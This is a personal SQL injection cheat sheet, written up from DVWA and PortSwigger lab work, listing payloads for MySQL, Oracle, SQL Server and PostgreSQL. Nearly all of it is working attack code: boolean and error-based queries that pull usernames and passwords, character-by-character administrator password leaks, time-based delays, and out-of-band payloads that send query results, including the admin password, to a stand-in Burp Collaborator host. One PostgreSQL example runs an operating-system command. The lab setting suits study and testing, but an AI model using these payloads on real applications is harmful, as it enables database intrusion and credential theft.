# 🌶️ SQLi Payload Cheat Sheet: DBs Folded fr fr

A quick-reference cheat sheet of the exact SQL injection payloads, conditional statements, and XML bypasses I documented while solving these labs. Safe to use for quick reference during testing and learning!

---

## 🧪 Faizan's Custom Lab Exploitation Payloads (DVWA & Active Attacks)
These are my exact customized payloads used to successfully exploit the live labs:

### 📊 1. MySQL Boolean-Based Probing (DVWA)
*   **Table Count Check:**
    ```sql
    1' and (select count(table_name) from information_schema.tables where table_schema=database())>1#
    ```
*   **Table Substring Probing (Finding 'guestbook', 'users'):**
    ```sql
    1' and substring((select table_name from information_schema.tables where table_schema=database() limit 0,1),1,1)='a'#
    ```
*   **Column Count Check (for 'users' table):**
    ```sql
    1' and (select count(column_name) from information_schema.columns where table_schema=database() and table_name='users' limit 0,1)>'1'#
    ```
*   **Exfiltration Length Check (Concatenated credentials):**
    ```sql
    1' and length((select group_concat(concat(user,0x2d,password)) from users))>200#
    ```
*   **Master Concatenated Character Exfiltration:**
    ```sql
    1' AND SUBSTRING((SELECT GROUP_CONCAT(concat(user,0x2d,password)) FROM users), 1, 1) = 'a' -- +
    ```

### 🛑 2. Oracle Divide-by-Zero Conditional Errors (PortSwigger)
*   **Condition Tester (Divide-by-Zero):**
    ```sql
    UgKz1orRXPh9Tcs9'||(SELECT CASE WHEN (1=1) THEN TO_CHAR(1/0) ELSE '' END FROM dual)||'
    ```
*   **Char-by-Char Password Leakage:**
    ```sql
    UgKz1orRXPh9Tcs9'||(SELECT CASE WHEN SUBSTR(password,1,1)='a' THEN TO_CHAR(1/0) ELSE '' END FROM users WHERE username='administrator')||'
    ```

### 🦉 3. Oracle Out-of-Band Exfiltration (DNS Leak)
*   **XXE DNS Trigger (Leaking admin password to Burp Collaborator):**
    ```sql
    x'+UNION+SELECT+EXTRACTVALUE(xmltype('<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE root [<!ENTITY % remote SYSTEM "http://'||(SELECT password FROM users WHERE username='administrator')||'.BURP-COLLABORATOR-SUBDOMAIN/">%remote;]>'),'/l')+FROM+dual--
    ```

### ⏱️ 4. Active Time-Based Delays
*   **PostgreSQL:**
    ```sql
    '; SELECT pg_sleep(10)--
    ```
*   **MySQL:**
    ```sql
    ' OR sleep(10)#
    ```
*   **SQL Server:**
    ```sql
    '; WAITFOR DELAY '0:0:10'--
    ```
*   **Oracle:**
    ```sql
    '||dbms_pipe.receive_message('a',10)--
    ```

---

## 🔍 General SQLi Reference Tables
General SQLi syntax across Oracle, Microsoft, PostgreSQL, and MySQL.

### 🔗 1. String Concatenation
Glueing multiple strings together like a boss.

| Database | Syntax |
| :--- | :--- |
| **Oracle** | `'foo'\|\|'bar'` |
| **Microsoft (SQL Server)** | `'foo'+'bar'` |
| **PostgreSQL** | `'foo'\|\|'bar'` |
| **MySQL** | `'foo' 'bar'` (Note the space between strings)<br>`CONCAT('foo','bar')` |

---

### ✂️ 2. Substrings (Extracting Part of a String)
Extracting characters char-by-char (1-based index). The following returns `ba` from `foobar`:

| Database | Syntax |
| :--- | :--- |
| **Oracle** | `SUBSTR('foobar', 4, 2)` |
| **Microsoft (SQL Server)** | `SUBSTRING('foobar', 4, 2)` |
| **PostgreSQL** | `SUBSTRING('foobar', 4, 2)` |
| **MySQL** | `SUBSTRING('foobar', 4, 2)` |

---

### 💬 3. Comments (Cutting Off the Rest of the Query)
Truncate the query to get rid of whatever annoying junk the application appends after your input.

| Database | Syntax |
| :--- | :--- |
| **Oracle** | `--comment` |
| **Microsoft (SQL Server)** | `--comment`<br>`/*comment*/` |
| **PostgreSQL** | `--comment`<br>`/*comment*/` |
| **MySQL** | `#comment`<br>`-- comment` (Note the space after the double dash)<br>`/*comment*/` |

---

### ℹ️ 4. Gathering Database Version
Finding out what version the database is running. Highly important before crafting advanced exploits.

| Database | Syntax |
| :--- | :--- |
| **Oracle** | `SELECT banner FROM v$version`<br>`SELECT version FROM v$instance` |
| **Microsoft (SQL Server)** | `SELECT @@version` |
| **PostgreSQL** | `SELECT version()` |
| **MySQL** | `SELECT @@version` |

---

### 📁 5. Enumerating Database Schema (Database Contents)
Mapping out all tables and columns from the database's internal registry.

| Database | Discover Tables | Discover Columns in Table |
| :--- | :--- | :--- |
| **Oracle** | `SELECT * FROM all_tables` | `SELECT * FROM all_tab_columns WHERE table_name = 'TABLE-NAME-HERE'` |
| **Microsoft (SQL Server)** | `SELECT * FROM information_schema.tables` | `SELECT * FROM information_schema.columns WHERE table_name = 'TABLE-NAME-HERE'` |
| **PostgreSQL** | `SELECT * FROM information_schema.tables` | `SELECT * FROM information_schema.columns WHERE table_name = 'TABLE-NAME-HERE'` |
| **MySQL** | `SELECT * FROM information_schema.tables` | `SELECT * FROM information_schema.columns WHERE table_name = 'TABLE-NAME-HERE'` |

*Note: Oracle is case-sensitive inside the data dictionary. Ensure your table name is in `UPPERCASE`!*

---

### 🛑 6. General Conditional Errors
Testing conditions by forcing the database to crash/throw a 500 error if your guess is True.

*   **Oracle:**
    ```sql
    SELECT CASE WHEN (YOUR-CONDITION-HERE) THEN TO_CHAR(1/0) ELSE NULL END FROM dual
    ```
*   **Microsoft (SQL Server):**
    ```sql
    SELECT CASE WHEN (YOUR-CONDITION-HERE) THEN 1/0 ELSE NULL END
    ```
*   **PostgreSQL:**
    ```sql
    1 = (SELECT CASE WHEN (YOUR-CONDITION-HERE) THEN 1/(SELECT 0) ELSE NULL END)
    ```
*   **MySQL:**
    ```sql
    SELECT IF(YOUR-CONDITION-HERE,(SELECT table_name FROM information_schema.tables),'a')
    ```

---

### 📢 7. Extracting Data via Visible Error Messages (Error-Based SQLi)
Forcing the database to leak sensitive strings directly inside the error text returned to the screen.

*   **Microsoft (SQL Server):**
    ```sql
    SELECT 'foo' WHERE 1 = (SELECT 'secret')
    ```
    *Output:* `Conversion failed when converting the varchar value 'secret' to data type int.`
*   **PostgreSQL:**
    ```sql
    SELECT CAST((SELECT password FROM users LIMIT 1) AS int)
    ```
    *Output:* `invalid input syntax for integer: "secret"`
*   **MySQL:**
    ```sql
    SELECT 'foo' WHERE 1=1 AND EXTRACTVALUE(1, CONCAT(0x5c, (SELECT 'secret')))
    ```
    *Output:* `XPATH syntax error: '\secret'`

---

### 🥞 8. Batched (or Stacked) Queries
Executing multiple, independent SQL statements in a single parameter string. Ideal for triggering blind delays or DNS resolutions.

*   **Oracle:** Does not support batched/stacked queries.
*   **Microsoft (SQL Server):**
    ```sql
    QUERY-1-HERE; QUERY-2-HERE
    QUERY-1-HERE QUERY-2-HERE
    ```
*   **PostgreSQL:**
    ```sql
    QUERY-1-HERE; QUERY-2-HERE
    ```
*   **MySQL:**
    ```sql
    QUERY-1-HERE; QUERY-2-HERE
    ```
    *(MySQL note: Typically disabled in web applications unless specific Python/PHP multi-query APIs are enabled).*

---

### ⏱️ 9. Unconditional Time Delays (10 Seconds)
Forcing the database thread to pause execution synchronously for 10 seconds.

| Database | Syntax |
| :--- | :--- |
| **Oracle** | `dbms_pipe.receive_message(('a'),10)` |
| **Microsoft (SQL Server)** | `WAITFOR DELAY '0:0:10'` |
| **PostgreSQL** | `SELECT pg_sleep(10)` |
| **MySQL** | `SELECT SLEEP(10)` |

---

### ⏳ 10. Conditional Time Delays
Pausing backend execution only if a specific boolean guess is True.

*   **Oracle:**
    ```sql
    SELECT CASE WHEN (YOUR-CONDITION-HERE) THEN 'a'||dbms_pipe.receive_message(('a'),10) ELSE NULL END FROM dual
    ```
*   **Microsoft (SQL Server):**
    ```sql
    IF (YOUR-CONDITION-HERE) WAITFOR DELAY '0:0:10'
    ```
*   **PostgreSQL:**
    ```sql
    SELECT CASE WHEN (YOUR-CONDITION-HERE) THEN pg_sleep(10) ELSE pg_sleep(0) END
    ```
*   **MySQL:**
    ```sql
    SELECT IF(YOUR-CONDITION-HERE,SLEEP(10),'a')
    ```

---

### 📡 11. DNS Lookup (Triggering Out-of-Band Calls)
Forcing the database to resolve an external DNS address using Burp Collaborator to confirm SQLi existence.

*   **Oracle:**
    *   *XXE Method (unpatched or older configurations):*
        ```sql
        SELECT EXTRACTVALUE(xmltype('<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE root [ <!ENTITY % remote SYSTEM "http://BURP-COLLABORATOR-SUBDOMAIN/"> %remote;]>'),'/l') FROM dual
        ```
    *   *UTL_INADDR Method (fully patched but requires privileges):*
        ```sql
        SELECT UTL_INADDR.get_host_address('BURP-COLLABORATOR-SUBDOMAIN')
        ```
*   **Microsoft (SQL Server):**
    ```sql
    exec master..xp_dirtree '//BURP-COLLABORATOR-SUBDOMAIN/a'
    ```
*   **PostgreSQL:**
    ```sql
    copy (SELECT '') to program 'nslookup BURP-COLLABORATOR-SUBDOMAIN'
    ```
*   **MySQL (Windows Only):**
    ```sql
    LOAD_FILE('\\\\BURP-COLLABORATOR-SUBDOMAIN\\a')
    SELECT ... INTO OUTFILE '\\\\BURP-COLLABORATOR-SUBDOMAIN\a'
    ```

---

### 📡📶 12. DNS Lookup with Data Exfiltration (DNS Leak)
Stealing query results directly inside the resolved subdomain of an out-of-band request.

*   **Oracle:**
    ```sql
    SELECT EXTRACTVALUE(xmltype('<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE root [ <!ENTITY % remote SYSTEM "http://'\|\|(SELECT YOUR-QUERY-HERE)\|\|'.BURP-COLLABORATOR-SUBDOMAIN/"> %remote;]>'),'/l') FROM dual
    ```
*   **Microsoft (SQL Server):**
    ```sql
    declare @p varchar(1024);set @p=(SELECT YOUR-QUERY-HERE);exec('master..xp_dirtree "//'+@p+'.BURP-COLLABORATOR-SUBDOMAIN/a"')
    ```
*   **PostgreSQL:**
    ```sql
    create OR replace function f() returns void as $$
    declare c text;
    declare p text;
    begin
    SELECT into p (SELECT YOUR-QUERY-HERE);
    c := 'copy (SELECT '''') to program ''nslookup '||p||'.BURP-COLLABORATOR-SUBDOMAIN''';
    execute c;
    END;
    $$ language plpgsql security definer;
    SELECT f();
    ```
*   **MySQL (Windows Only):**
    ```sql
    SELECT YOUR-QUERY-HERE INTO OUTFILE '\\\\BURP-COLLABORATOR-SUBDOMAIN\a'
    ```
